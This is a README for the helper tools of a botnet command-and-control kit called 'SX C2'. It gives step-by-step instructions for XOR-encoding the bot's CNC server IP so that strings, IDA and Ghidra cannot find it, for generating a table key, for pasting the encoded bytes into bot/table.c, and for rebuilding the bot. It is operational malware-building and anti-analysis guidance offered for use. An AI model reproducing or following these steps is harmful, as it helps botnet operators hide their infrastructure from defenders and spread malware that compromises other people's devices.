# SX C2 — Tools

Helper tools for preparing the bot before compilation.

---

## xor.c — XOR String Generator

**Purpose:** XOR-encodes sensitive strings (like the CNC server IP) so they are not stored as plaintext in the bot binary. This prevents the IP from being found by string analysis tools (`strings`, IDA, Ghidra).

### Build

```bash
cd tools
gcc xor.c -o xor
```

### Usage

```bash
./xor "<string>" <length>
```

**Example — encoding a CNC IP:**
```bash
./xor "1.2.3.4" 15
```

**Output:**
```c
unsigned char str[] = "\x4b\x0e\x0d\x0a\x0f\x0a\x0d\x0a\x00\x00\x00\x00\x00\x00\x00";
unsigned int str_len = 15;
```

### Applying to bot/table.c

After running xor, place the output in `bot/table.c` inside the `table_init()` function:

```c
// Before (old server IP)
add_entry(TABLE_CNC_DOMAIN, "\x41\x74\x6f\x6d\x69\x63...", 12);

// After (new server IP — use your xor output)
add_entry(TABLE_CNC_DOMAIN, "\x4b\x0e\x0d\x0a\x0f\x0a\x0d\x0a\x00\x00\x00\x00\x00\x00\x00", 15);
```

**Important:** The length value (second-to-last argument) must match the `<length>` you passed to `./xor`.

**Every time the server IP changes:**
1. `./xor "<new_ip>" <length>`
2. Update `bot/table.c`
3. Rebuild the bot with `./build.sh`

---

## gen_keys.c — XOR Key Generator

**Purpose:** Generates a random XOR key for the string table.

### Build

```bash
gcc gen_keys.c -o gen_keys
```

### Usage

```bash
./gen_keys
```

**Output:**
```
Key: 0xDEADBEEF
```

Place the generated key in `bot/table.h`:

```c
#define TABLE_KEY 0xDEADBEEF
```

**Critical:** The key in `table.h` must match the key used when encoding strings with `xor.c`. If they differ, the bot will decrypt garbage and fail to connect.

---

## Workflow Summary

```
1. ./gen_keys              → generates TABLE_KEY
2. Update bot/table.h      → paste TABLE_KEY
3. Update tools/xor.c      → use same TABLE_KEY
4. ./xor "SERVER_IP" 15    → generates XOR bytes
5. Update bot/table.c      → paste XOR bytes
6. ./build.sh              → compile bot with encoded strings
```
